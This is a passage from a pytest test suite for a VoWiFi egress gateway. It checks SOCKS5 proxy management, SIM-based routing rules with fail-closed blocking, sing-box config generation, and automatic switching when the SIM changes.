        assert [p["id"] for p in listing] == [proxy["id"]]
        assert "passwall-secret" not in json.dumps(listing)

    def test_patch_echoing_the_mask_keeps_the_password(self, auth):
        proxy = _add_proxy(auth, password="passwall-secret")
        masked = auth.get("/api/v1/egress/proxies").json()["proxies"][0]["password"]
        assert "•" in masked
        res = auth.patch(f"/api/v1/egress/proxies/{proxy['id']}", json={
            "password": masked, "name": "香港 HK (改)", "region": "HK",
        })
        assert res.status_code == 200, res.text
        assert res.json()["proxy"]["name"] == "香港 HK (改)"
        assert auth.app.state.egress.get_proxy_row(proxy["id"])["password"] == "passwall-secret"
        # an explicit empty password clears it
        auth.patch(f"/api/v1/egress/proxies/{proxy['id']}", json={"password": ""})
        assert auth.app.state.egress.get_proxy_row(proxy["id"])["password"] == ""
        assert auth.get("/api/v1/egress/proxies").json()["proxies"][0]["password_set"] is False

    def test_validation(self, auth):
        assert auth.post("/api/v1/egress/proxies", json={"host": "", "port": 1081}).status_code == 422
        assert auth.post("/api/v1/egress/proxies", json={"host": "h", "port": 0}).status_code == 422
        assert auth.post("/api/v1/egress/proxies", json={"host": "h", "port": 70000}).status_code == 422
        assert auth.post("/api/v1/egress/proxies", json={
            "host": "http://192.168.1.1", "port": 1081,
        }).status_code == 422
        assert auth.post("/api/v1/egress/proxies", json={"host": "h", "port": 1081}).status_code == 200
        assert auth.patch("/api/v1/egress/proxies/999", json={"name": "x"}).status_code == 404
        assert auth.delete("/api/v1/egress/proxies/999").status_code == 404

    def test_probe_persists_udp_result(self, egress_client):
        proxy = _add_proxy(egress_client)
        res = egress_client.post(f"/api/v1/egress/proxies/{proxy['id']}/probe")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True and body["result"]["udp_ok"] is True
        stored = body["proxy"]
        assert stored["last_probe_ok"] is True and stored["last_udp_ok"] is True
        assert stored["last_probe_ms"] == 42
        assert "UDP 转发正常" in stored["last_probe_detail"]
        # the injected prober was used (no real socket) with the stored creds
        assert egress_client.probe_calls[-1]["port"] == 1081
        events = egress_client.get("/api/v1/audit?category=egress").json()["events"]
        assert any(e["action"] == "probe" for e in events)
        assert egress_client.post("/api/v1/egress/proxies/999/probe").status_code == 404

    def test_delete_detaches_rules_and_manual_pin(self, auth):
        proxy = _add_proxy(auth)
        other = _add_proxy(auth, name="美国 US", port=1082)
        rule = _add_rule(auth, "454", "00", proxy["id"])
        keep = _add_rule(auth, "310", "240", other["id"])
        auth.post("/api/v1/egress/config", json={"mode": "manual", "manual_proxy_id": proxy["id"]})
        assert auth.get("/api/v1/egress/status").json()["config"]["manual_proxy_id"] == proxy["id"]

        res = auth.delete(f"/api/v1/egress/proxies/{proxy['id']}")
        assert res.status_code == 200 and res.json()["rules_cleared"] == 1
        rules = {r["id"]: r for r in auth.get("/api/v1/egress/rules").json()["rules"]}
        assert rules[rule["id"]]["proxy_id"] is None
        assert rules[keep["id"]]["proxy_id"] == other["id"]
        assert auth.get("/api/v1/egress/status").json()["config"]["manual_proxy_id"] is None

    def test_deleted_node_is_not_reusable_by_a_rule(self, auth):
        proxy = _add_proxy(auth)
        auth.delete(f"/api/v1/egress/proxies/{proxy['id']}")
        assert auth.post("/api/v1/egress/rules", json={
            "mcc": "454", "mnc": "00", "proxy_id": proxy["id"],
        }).status_code == 422


class TestEgressRulesCrud:
    def test_create_defaults_and_computed_domain(self, auth):
        proxy = _add_proxy(auth, name="香港 HK")
        rule = _add_rule(auth, "454", "00", proxy["id"], name="Lucky HK")
        assert rule["epdg_domain"] == "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org"
        assert rule["plmn"] == "454-00"
        assert rule["enabled"] is True and rule["fail_closed"] is True and rule["auto_switch"] is True
        assert rule["carrier_label"]
        assert rule["proxy_id"] == proxy["id"] and rule["proxy_name"] == "香港 HK"
        assert rule["proxy_address"] == "192.168.1.10:1081"
        assert rule["proxy_available"] is True
        assert auth.get("/api/v1/egress/rules").json()["rules"][0]["id"] == rule["id"]

    def test_create_rejects_bad_plmn(self, auth):
        assert auth.post("/api/v1/egress/rules", json={"mcc": "45", "mnc": "00"}).status_code == 422
        assert auth.post("/api/v1/egress/rules", json={"mcc": "454", "mnc": "2400"}).status_code == 422
        assert auth.post("/api/v1/egress/rules", json={"mcc": "454"}).status_code == 422

    def test_epdg_override_is_used(self, auth):
        rule = auth.post("/api/v1/egress/rules", json={
            "mcc": "454", "mnc": "00", "epdg_override": "Epdg.Custom.Example.COM",
        }).json()["rule"]
        assert rule["epdg_domain"] == "epdg.custom.example.com"
        assert auth.post("/api/v1/egress/rules", json={
            "mcc": "454", "mnc": "03", "epdg_override": "bad host",
        }).status_code == 422

    def test_patch_and_delete(self, auth):
        first = _add_proxy(auth)
        second = _add_proxy(auth, name="美国 US", port=1082)
        rule = _add_rule(auth, "454", "00", first["id"])
        upd = auth.patch(f"/api/v1/egress/rules/{rule['id']}", json={
            "proxy_id": second["id"], "fail_closed": False, "enabled": False,
        })
        assert upd.status_code == 200, upd.text
        updated = upd.json()["rule"]
        assert updated["proxy_id"] == second["id"]
        assert updated["fail_closed"] is False and updated["enabled"] is False
        assert updated["mcc"] == "454" and updated["mnc"] == "00"
        # explicit null detaches the rule
        detached = auth.patch(f"/api/v1/egress/rules/{rule['id']}", json={"proxy_id": None}).json()["rule"]
        assert detached["proxy_id"] is None
        assert auth.patch("/api/v1/egress/rules/9999", json={"name": "x"}).status_code == 404
        assert auth.delete(f"/api/v1/egress/rules/{rule['id']}").status_code == 200
        assert auth.delete(f"/api/v1/egress/rules/{rule['id']}").status_code == 404
        assert auth.get("/api/v1/egress/rules").json()["rules"] == []

    def test_active_matches_follow_agent_slot(self, auth, agent):
        body = auth.get("/api/v1/egress/status").json()
        us = [m for m in body["active_matches"] if m["plmn"] == "310-240"]
        assert len(us) == 1 and us[0]["matched"] is False
        assert us[0]["epdg_domain"] == "epdg.epc.mnc240.mcc310.pub.3gppnetwork.org"
        proxy = _add_proxy(auth)
        rule = _add_rule(auth, "310", "240", proxy["id"])
        matched = [m for m in auth.get("/api/v1/egress/status").json()["active_matches"]
                   if m["plmn"] == "310-240"]
        assert matched[0]["matched"] is True and matched[0]["rule_id"] == rule["id"]
        assert matched[0]["proxy_id"] == proxy["id"]

    def test_rule_probe_still_reports_epdg_diagnostics(self, app_factory):
        app = app_factory(
            egress_dns_resolver=lambda d: {"ok": True, "addresses": ["203.0.113.10"], "error": None, "elapsed_ms": 1},
        )
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})

            async def ike(ip):
                return {"ok": True, "status": "answered", "error": None, "elapsed_ms": 38}

            c.app.state.egress._ike_prober = ike
            rule = c.post("/api/v1/egress/rules", json={"mcc": "454", "mnc": "00"}).json()["rule"]
            body = c.post(f"/api/v1/egress/rules/{rule['id']}/probe").json()
            assert body["ok"] is True
            assert body["epdg_domain"] == "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org"
            assert body["dns"]["ok"] is True and body["fake_ip"] is False
            assert body["udp"]["status"] == "answered"
            stored = c.get("/api/v1/egress/rules").json()["rules"][0]
            assert stored["last_probe_ok"] is True
            assert c.post("/api/v1/egress/rules/999/probe").status_code == 404


class TestActiveTargetResolution:
    """The heart of the design: which outbound carries the phone, and why."""

    def test_auto_follows_the_active_sim(self, auth, agent):
        _save_gateway(auth)
        hk = _add_proxy(auth, name="香港 HK", port=1081)
        us = _add_proxy(auth, name="美国 US", host="192.168.1.10", port=1082)
        _add_rule(auth, "454", "00", hk["id"])
        _add_rule(auth, "310", "240", us["id"])
        body = auth.get("/api/v1/egress/status").json()
        target = body["active_target"]
        # the test agent's SIM1 is T-Mobile 310-240 (IWLAN)
        assert target["plmn"] == "310-240"
        assert target["outbound"] == f"socks-{us['id']}"
        assert target["proxy_id"] == us["id"]
        assert target["action"] == "proxy"
        assert "自动跟随 310-240" in target["detail"]
        assert body["active_label"] == "PassWall 美国 US SOCKS5 (192.168.1.10:1082)"

    def test_manual_override_wins_over_the_sim(self, auth, agent):
        hk = _add_proxy(auth, name="香港 HK", port=1081)
        us = _add_proxy(auth, name="美国 US", port=1082)
        _add_rule(auth, "310", "240", us["id"])
        _save_gateway(auth, mode="manual", manual_proxy_id=hk["id"])
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == f"socks-{hk['id']}" and target["proxy_id"] == hk["id"]
        assert "手动指定" in target["detail"]

    def test_manual_without_a_node_is_fail_closed(self, auth, agent):
        _save_gateway(auth, mode="manual")
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "block" and target["action"] == "block"
        assert target["fail_closed"] is True

    def test_direct_mode_ignores_rules(self, auth, agent):
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"])
        _save_gateway(auth, mode="direct")
        body = auth.get("/api/v1/egress/status").json()
        assert body["active_target"]["outbound"] == "direct"
        assert body["active_target"]["detail"] == "手动设为全部直连"
        assert body["active_label"] == "全部直连"

    def test_block_mode(self, auth, agent):
        _save_gateway(auth, mode="block")
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "block" and "Fail-Closed" in target["detail"]

    def test_default_action_when_no_rule_matches(self, auth, agent):
        _save_gateway(auth, default_action="block")
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "block"
        _save_gateway(auth, default_action="direct")
        assert auth.get("/api/v1/egress/status").json()["active_target"]["outbound"] == "direct"

    def test_rule_without_auto_switch_is_ignored(self, auth, agent):
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"], auto_switch=False)
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "direct" and target["rule_id"] is None

    def test_disabled_rule_is_ignored(self, auth, agent):
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"], enabled=False)
        assert auth.get("/api/v1/egress/status").json()["active_target"]["outbound"] == "direct"

    def test_rule_without_proxy_is_fail_closed_or_direct(self, auth, agent):
        _save_gateway(auth)
        _add_rule(auth, "310", "240", None)
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "block" and target["fail_closed"] is True
        rule = auth.get("/api/v1/egress/rules").json()["rules"][0]
        auth.patch(f"/api/v1/egress/rules/{rule['id']}", json={"fail_closed": False})
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "direct"

    def test_fail_closed_blocks_after_a_failed_udp_probe(self, app_factory, agent):
        """A node that failed its UDP probe must never carry VoWiFi."""
        results = {"ok": False, "tcp_ok": True, "auth_ok": True, "udp_ok": False,
                   "dns_ok": None, "relay": None, "ms": 500, "stage": "udp",
                   "error": "1.1.1.1:53 无回应", "detail": "TCP 连通但 UDP ASSOCIATE 失败"}

        async def broken(host, port, *, username="", password=""):
            return dict(results)

        app = app_factory(egress_socks_prober=broken)
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            _save_gateway(c)
            proxy = _add_proxy(c, port=1081)
            rule = _add_rule(c, "310", "240", proxy["id"])
            # before any probe: unknown → the node may carry traffic
            assert c.get("/api/v1/egress/status").json()["active_target"]["proxy_id"] == proxy["id"]
            probe = c.post(f"/api/v1/egress/proxies/{proxy['id']}/probe").json()
            assert probe["ok"] is False and probe["proxy"]["last_udp_ok"] is False
            target = c.get("/api/v1/egress/status").json()["active_target"]
            assert target["outbound"] == "block"
            assert target["action"] == "block" and target["fail_closed"] is True
            assert target["detail"] == "节点 UDP 探活失败，已触发 Fail-Closed 阻断"
            # turning Fail-Closed off lets it through again (explicit opt-out)
            c.patch(f"/api/v1/egress/rules/{rule['id']}", json={"fail_closed": False})
            target = c.get("/api/v1/egress/status").json()["active_target"]
            assert target["outbound"] == f"socks-{proxy['id']}"

    def test_manual_pin_also_respects_fail_closed(self, app_factory):
        async def broken(host, port, *, username="", password=""):
            return {"ok": False, "tcp_ok": True, "auth_ok": True, "udp_ok": False,
                    "dns_ok": None, "relay": None, "ms": 500, "detail": "UDP 失败"}

        app = app_factory(egress_socks_prober=broken)
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            proxy = _add_proxy(c)
            c.post(f"/api/v1/egress/proxies/{proxy['id']}/probe")
            assert c.app.state.egress.get_proxy_row(proxy["id"])["last_udp_ok"] == 0
            _save_gateway(c, mode="manual", manual_proxy_id=proxy["id"])
            target = c.get("/api/v1/egress/status").json()["active_target"]
            assert target["outbound"] == "block"

    def test_manual_pin_to_disabled_node_is_blocked(self, auth):
        proxy = _add_proxy(auth)
        _save_gateway(auth, mode="manual", manual_proxy_id=proxy["id"])
        auth.patch(f"/api/v1/egress/proxies/{proxy['id']}", json={"enabled": False})
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "block"
        assert "已删除或停用" in target["detail"]

    def test_disabled_gateway_is_always_direct(self, auth, agent):
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"])
        _save_gateway(auth, enabled=False)
        target = auth.get("/api/v1/egress/status").json()["active_target"]
        assert target["outbound"] == "direct"
        assert "未启用" in target["detail"]

    def test_resolution_is_pure_and_unit_testable(self, tmp_path):
        """Exercise every branch through the service directly (no HTTP)."""
        from app.db import Database
        from app.egress import EgressService

        db = Database(tmp_path / "unit.db")
        db.connect()
        try:
            service = EgressService(db, None, _NullLive(), config_dir=tmp_path)
            proxy = service.create_proxy({"name": "HK", "host": "192.168.1.10", "port": 1081})
            rule = service.create_rule({"mcc": "454", "mnc": "00", "proxy_id": proxy["id"]})
            service.save_config({"enabled": True})
            slots = [{"slot_index": 0, "mcc": "454", "mnc": "00", "network_type": "IWLAN",
                      "is_vowifi": True, "sim_state": "LOADED"}]
            target = service.resolve_active_target(slots)
            assert target["outbound"] == f"socks-{proxy['id']}" and target["plmn"] == "454-00"
            # the ePDG domain is still computed for the export/diagnostics
            assert rule["epdg_domain"] == "epdg.epc.mnc000.mcc454.pub.3gppnetwork.org"
            # …and the SIM-less case falls back to default_action
            assert service.resolve_active_target([])["outbound"] == "direct"
            service.save_config({"default_action": "block"})
            assert service.resolve_active_target([])["outbound"] == "block"
        finally:
            db.close()


class _NullLive:
    """Minimal ``LiveService`` stand-in for direct-service unit tests."""

    def audit(self, *a, **kw):
        return None

    def broadcast_soon(self, *a, **kw):
        return None


class TestSingboxConfigGeneration:
    def test_zero_fake_ip_and_private_lan_always_direct(self, auth, agent):
        _save_gateway(auth)
        proxy = _add_proxy(auth, password="s3cret")
        _add_rule(auth, "310", "240", proxy["id"])
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        flat = json.dumps(doc).lower()
        assert "fakeip" not in flat and "fake-ip" not in flat
        assert "198.18" not in flat
        # every DNS server is a plain udp resolver
        assert {s["type"] for s in doc["dns"]["servers"]} == {"udp"}
        assert doc["dns"]["strategy"] == "prefer_ipv4"
        # LAN safety net is the first routing rule after the DNS hijack
        rules = doc["route"]["rules"]
        assert rules[0] == {"protocol": "dns", "action": "hijack-dns"}
        assert rules[1] == {"ip_is_private": True, "outbound": "direct"}
        # …and the final outbound is the active PassWall node
        assert doc["route"]["final"] == f"socks-{proxy['id']}"
        assert doc["route"]["default_domain_resolver"] == "dns-local"
        assert doc["route"]["auto_detect_interface"] is True
        assert doc["log"]["level"] == "warn"

    def test_dns_remote_is_routed_through_the_active_socks5(self, auth, agent):
        _save_gateway(auth, remote_dns="8.8.8.8")
        proxy = _add_proxy(auth, password="s3cret")
        _add_rule(auth, "310", "240", proxy["id"])
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        servers = {s["tag"]: s for s in doc["dns"]["servers"]}
        assert servers["dns-local"] == {
            "type": "udp", "tag": "dns-local", "server": "192.168.1.10", "detour": "direct",
        }
        assert servers["dns-remote"] == {
            "type": "udp", "tag": "dns-remote", "server": "8.8.8.8", "detour": f"socks-{proxy['id']}",
        }
        assert doc["dns"]["final"] == "dns-remote"
        # the bypass rule-sets resolve through the LAN resolver
        dns_rules = doc["dns"]["rules"]
        assert any("geosite-cn" in r.get("rule_set", []) and r["server"] == "dns-local"
                   for r in dns_rules)
        outbounds = {o["tag"]: o for o in doc["outbounds"]}
        entry = outbounds[f"socks-{proxy['id']}"]
        assert entry["type"] == "socks" and entry["version"] == "5"
        assert entry["server"] == "192.168.1.10" and entry["server_port"] == 1081
        assert entry["password"] == "s3cret"           # the sidecar needs the real secret
        assert "network" in entry.get("network", "") or "network" not in entry

    def test_official_sagerent_rule_sets(self, auth, agent):
        """Bypass uses official binary .srs rule-sets, not hand-typed lists."""
        _save_gateway(auth)
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"])
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        rule_set = {r["tag"]: r for r in doc["route"]["rule_set"]}
        assert list(rule_set) == ["geosite-cn", "geoip-cn", "geosite-google",
                                  "geosite-xiaomi", "geosite-apple"]
        assert rule_set["geosite-cn"]["url"] == (
            "https://raw.githubusercontent.com/SagerNet/sing-geosite/rule-set/geosite-cn.srs")
        assert rule_set["geoip-cn"]["url"] == (
            "https://raw.githubusercontent.com/SagerNet/sing-geoip/rule-set/geoip-cn.srs")
        assert rule_set["geosite-google"]["url"] == (
            "https://raw.githubusercontent.com/SagerNet/sing-geosite/rule-set/geosite-google.srs")
        assert rule_set["geosite-xiaomi"]["url"] == (
            "https://raw.githubusercontent.com/SagerNet/sing-geosite/rule-set/geosite-xiaomi.srs")
        assert rule_set["geosite-apple"]["url"] == (
            "https://raw.githubusercontent.com/SagerNet/sing-geosite/rule-set/geosite-apple.srs")
        for entry in rule_set.values():
            assert entry["type"] == "remote"
            assert entry["format"] == "binary"
            assert entry["update_interval"] == "7d"
            # the .srs download goes out through the active SOCKS5 node
            assert entry["download_detour"] == f"socks-{proxy['id']}"
        # route rules reference them and send them direct
        rules = doc["route"]["rules"]
        assert {"rule_set": ["geosite-cn", "geoip-cn"], "outbound": "direct"} in rules
        assert {"rule_set": ["geosite-google"], "outbound": "direct"} in rules
        assert {"rule_set": ["geosite-xiaomi", "geosite-apple"], "outbound": "direct"} in rules
        # DNS for bypassed traffic resolves through the LAN resolver
        assert {"rule_set": ["geosite-cn", "geoip-cn", "geosite-google",
                             "geosite-xiaomi", "geosite-apple"], "server": "dns-local"} in doc["dns"]["rules"]

    def test_custom_bypass_lists_sit_next_to_the_rule_sets(self, auth, agent):
        _save_gateway(auth, custom_bypass_domains=["corp.example", "nas.lan"],
                      custom_bypass_cidrs=["203.0.113.0/24", "198.51.100.7"])
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"])
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        rules = doc["route"]["rules"]
        suffixes = set().union(*[set(r.get("domain_suffix") or []) for r in rules])
        cidrs = set().union(*[set(r.get("ip_cidr") or []) for r in rules])
        assert {"corp.example", "nas.lan"} <= suffixes
        assert {"203.0.113.0/24", "198.51.100.7"} <= cidrs
        # they come right after the rule-set rules and before Fail-Closed
        idx_rs = [i for i, r in enumerate(rules) if r.get("rule_set")]
        idx_custom = [i for i, r in enumerate(rules) if r.get("domain_suffix") or r.get("ip_cidr")]
        assert max(idx_rs) < min(idx_custom)
        assert all(r["outbound"] == "direct" for r in rules if r.get("domain_suffix") or r.get("ip_cidr"))
        assert {"domain_suffix": ["corp.example", "nas.lan"], "server": "dns-local"} in doc["dns"]["rules"]
        assert not any(r.get("action") == "reject" for r in rules)

    def test_each_toggle_pulls_only_its_own_rule_sets(self, auth, agent):
        _save_gateway(auth, bypass_china=True, bypass_google=False, bypass_xiaomi_apple=False)
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        assert [r["tag"] for r in doc["route"]["rule_set"]] == ["geosite-cn", "geoip-cn"]
        assert {"rule_set": ["geosite-cn", "geoip-cn"], "outbound": "direct"} in doc["route"]["rules"]

        _save_gateway(auth, bypass_china=False, bypass_google=True, bypass_xiaomi_apple=False)
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        assert [r["tag"] for r in doc["route"]["rule_set"]] == ["geosite-google"]
        # DNS only routes the enabled list
        assert {"rule_set": ["geosite-google"], "server": "dns-local"} in doc["dns"]["rules"]

        _save_gateway(auth, bypass_china=False, bypass_google=False, bypass_xiaomi_apple=True)
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        assert [r["tag"] for r in doc["route"]["rule_set"]] == ["geosite-xiaomi", "geosite-apple"]

    def test_rule_sets_omitted_when_every_toggle_is_off(self, auth, agent):
        _save_gateway(auth, bypass_china=False, bypass_google=False, bypass_xiaomi_apple=False)
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"])
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        assert "rule_set" not in doc["route"]
        assert not any("rule_set" in r for r in doc["route"]["rules"])
        assert not any("rule_set" in r for r in doc["dns"]["rules"])
        # the LAN safety net is still first
        assert doc["route"]["rules"][1] == {"ip_is_private": True, "outbound": "direct"}
        assert [o["type"] for o in doc["outbounds"]] == ["direct", "socks"]

    def test_rule_sets_download_direct_without_a_node(self, auth, agent):
        _save_gateway(auth, mode="direct")
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        assert {r["download_detour"] for r in doc["route"]["rule_set"]} == {"direct"}

    def test_fail_closed_emits_a_reject_catch_all(self, auth, agent):
        _save_gateway(auth, mode="block")
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        rules = doc["route"]["rules"]
        assert rules[-1] == {"action": "reject"}
        assert {"ip_is_private": True, "outbound": "direct"} in rules
        # no legacy `block` outbound (removed in sing-box 1.11)
        assert [o["type"] for o in doc["outbounds"]] == ["direct"]
        assert doc["route"]["final"] == "direct"

    def test_all_enabled_nodes_are_listed(self, auth, agent):
        one = _add_proxy(auth, name="HK", port=1081)
        two = _add_proxy(auth, name="US", port=1082)
        off = _add_proxy(auth, name="UK", port=1083)
        auth.patch(f"/api/v1/egress/proxies/{off['id']}", json={"enabled": False})
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        tags = [o["tag"] for o in doc["outbounds"]]
        assert tags == ["direct", f"socks-{one['id']}", f"socks-{two['id']}"]

    def test_tproxy_and_tun_inbounds(self, auth, agent):
        _save_gateway(auth, inbound_mode="tproxy", tproxy_port=7896, dns_listen_port=5353)
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        inbounds = {i["type"]: i for i in doc["inbounds"]}
        assert set(inbounds) == {"direct", "tproxy"}
        assert inbounds["tproxy"]["listen_port"] == 7896
        assert inbounds["tproxy"]["network"] == "tcp,udp"
        assert inbounds["tproxy"]["sniff"] is True
        assert inbounds["direct"]["listen_port"] == 5353
        _save_gateway(auth, inbound_mode="tun", tun_address="172.20.0.1/30")
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        assert len(doc["inbounds"]) == 1
        tun = doc["inbounds"][0]
        assert tun["type"] == "tun" and tun["address"] == ["172.20.0.1/30"]
        assert tun["auto_route"] is True and tun["strict_route"] is True and tun["sniff"] is True

    def test_direct_mode_has_no_remote_dns(self, auth, agent):
        _save_gateway(auth, mode="direct")
        doc = json.loads(auth.get("/api/v1/egress/export?format=sing-box").text)
        assert [s["tag"] for s in doc["dns"]["servers"]] == ["dns-local"]
        assert doc["dns"]["final"] == "dns-local"
        assert doc["route"]["final"] == "direct"


class TestEgressApply:
    def test_apply_writes_singbox_and_active_meta_atomically(self, auth, agent):
        proxy = _add_proxy(auth)
        _add_rule(auth, "310", "240", proxy["id"])
        _save_gateway(auth)
        res = auth.post("/api/v1/egress/apply")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True and body["trigger"] == "manual"
        path = Path(body["path"])
        assert path.name == "sing-box.json" and path.parent.name == "egress"
        assert path.exists()
        assert oct(path.stat().st_mode & 0o777) == "0o600"      # can hold a password
        doc = json.loads(path.read_text(encoding="utf-8"))
        assert doc["route"]["final"] == f"socks-{proxy['id']}"
        meta_path = Path(body["meta_path"])
        assert meta_path.name == "active.json"
        meta = json.loads(meta_path.read_text(encoding="utf-8"))
        assert meta["outbound"] == f"socks-{proxy['id']}" and meta["plmn"] == "310-240"
        assert meta["trigger"] == "manual"
        assert "美国" not in meta["label"] or "SOCKS5" in meta["label"]
        status = auth.get("/api/v1/egress/status").json()
        assert status["config_written_at"] == body["config_written_at"]
        assert status["applied"]["outbound"] == f"socks-{proxy['id']}"
        events = auth.get("/api/v1/audit?category=egress").json()["events"]
        assert any(e["action"] == "apply" for e in events)

    def test_apply_is_idempotent_and_keeps_a_valid_json(self, auth, agent):
        _save_gateway(auth)
        first = auth.post("/api/v1/egress/apply").json()
        second = auth.post("/api/v1/egress/apply").json()
        assert first["sha256"] == second["sha256"]
        json.loads(Path(second["path"]).read_text(encoding="utf-8"))
        # no temp files are left behind by the atomic replace
        leftovers = [p.name for p in Path(second["path"]).parent.iterdir() if p.name.endswith(".tmp")]
        assert leftovers == []

    def test_default_output_path_is_data_dir_egress(self, auth, agent):
        status = auth.get("/api/v1/egress/status").json()
        assert status["config_output_path"].endswith(str(Path("egress") / "sing-box.json"))
        assert "data" in status["config_output_path"]

    def test_custom_output_path(self, auth, agent, tmp_path):
        target = tmp_path / "custom" / "sidecar.json"
        auth.post("/api/v1/egress/config", json={"config_output_path": str(target)})
        body = auth.post("/api/v1/egress/apply").json()
        assert body["path"] == str(target)
        assert target.exists()
        assert (target.parent / "active.json").exists()

    def test_reload_command_runs_only_when_configured(self, auth, agent, monkeypatch, tmp_path):
        marker = tmp_path / "reloaded"
        monkeypatch.setenv("GATEWAY_EGRESS_RELOAD_CMD", f"/bin/sh -c 'touch {marker}'")
        auth.post("/api/v1/egress/apply")
        assert marker.exists()
        monkeypatch.delenv("GATEWAY_EGRESS_RELOAD_CMD")
        assert auth.post("/api/v1/egress/apply").json()["reload"] is None

    def test_rule_change_regenerates_the_config(self, auth, agent):
        _save_gateway(auth)
        proxy = _add_proxy(auth)
        # the rule is created while the gateway is already switched on → the
        # config file must be regenerated for it without pressing "apply"
        _add_rule(auth, "310", "240", proxy["id"])
        doc = _written_config(auth)
        assert doc["route"]["final"] == f"socks-{proxy['id']}"


class TestAutoSwitchOnSimChange:
    def test_auto_apply_on_hello_and_deduped_on_heartbeat(self, egress_client):
        _save_gateway(egress_client)
        hk = _add_proxy(egress_client, name="香港 HK", port=1081)
        us = _add_proxy(egress_client, name="美国 US", port=1082)
        _add_rule(egress_client, "310", "240", us["id"])
        hk_rule = _add_rule(egress_client, "454", "00", hk["id"])
        us_slot = {**SLOT0, "mcc": "310", "mnc": "240"}
        hk_slot = {**SLOT0, "carrier": "Lucky HK", "mcc": "454", "mnc": "00"}
        with egress_client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            mock = MockAgent(ws).start(hello=False)
            try:
                mock.send_hello(slots=[us_slot])
                path = egress_client.app.state.egress.output_path()
                assert _wait(lambda: path.exists())
                assert _wait(lambda: json.loads(path.read_text())["route"]["final"] == f"socks-{us['id']}")
                mtime = path.stat().st_mtime_ns
                # many heartbeats with the same SIM must not rewrite the file
                for _ in range(4):
                    mock.send_status()
                time.sleep(0.5)
                assert path.stat().st_mtime_ns == mtime
                events = _wait(lambda: any(
                    e["action"] == "auto_switch" and "310-240" in (e["message"] or "")
                    for e in egress_client.get("/api/v1/audit?category=egress").json()["events"]
                ))
                assert events
                # ---- SIM change → 454-00 → Hong Kong node ------------------
                mock.send("status", {"battery_pct": 70, "charging": False, "slots": [hk_slot]})
                assert _wait(
                    lambda: json.loads(path.read_text())["route"]["final"] == f"socks-{hk['id']}"
                )
                meta = json.loads(path.with_name("active.json").read_text())
                assert meta["plmn"] == "454-00" and meta["rule_id"] == hk_rule["id"]
                assert meta["trigger"] == "auto_sim_switch"
                assert "香港 HK" in meta["label"]
            finally:
                mock.stop()

    def test_sim_switch_to_failed_node_blocks(self, app_factory):
        """A switch to a SIM whose node failed UDP must fail closed in the file."""
        async def prober(host, port, *, username="", password=""):
            ok = port == 1081
            return {"ok": ok, "tcp_ok": True, "auth_ok": True, "udp_ok": ok, "dns_ok": ok,
                    "relay": None, "ms": 30,
                    "detail": "UDP 正常" if ok else "TCP 连通但 UDP ASSOCIATE 失败"}

        app = app_factory(egress_socks_prober=prober)
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            hk = _add_proxy(c, name="HK", port=1081)
            bad = _add_proxy(c, name="UK", port=1083)
            c.post(f"/api/v1/egress/proxies/{bad['id']}/probe")     # fails UDP
            c.post(f"/api/v1/egress/proxies/{hk['id']}/probe")      # fine
            _save_gateway(c)                                       # auto mode, no auto-apply yet
            _add_rule(c, "454", "00", hk["id"])
            _add_rule(c, "234", "20", bad["id"], fail_closed=True)
            _save_gateway(c)
            path = c.app.state.egress.output_path()
            with c.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
                mock = MockAgent(ws).start(hello=False)
                try:
                    mock.send_hello(slots=[{**SLOT0, "mcc": "454", "mnc": "00"}])
                    assert _wait(lambda: path.exists() and
                                 json.loads(path.read_text())["route"]["final"] == f"socks-{hk['id']}")
                    mock.send("status", {"battery_pct": 70, "charging": False,
                                         "slots": [{**SLOT0, "mcc": "234", "mnc": "20"}]})
                    assert _wait(lambda: any(
                        r == {"action": "reject"}
                        for r in json.loads(path.read_text())["route"]["rules"]
                    ))
                    rules = json.loads(path.read_text())["route"]["rules"]
                    assert rules[-1] == {"action": "reject"}
                    meta = json.loads(path.with_name("active.json").read_text())
                    assert meta["outbound"] == "block" and meta["plmn"] == "234-20"
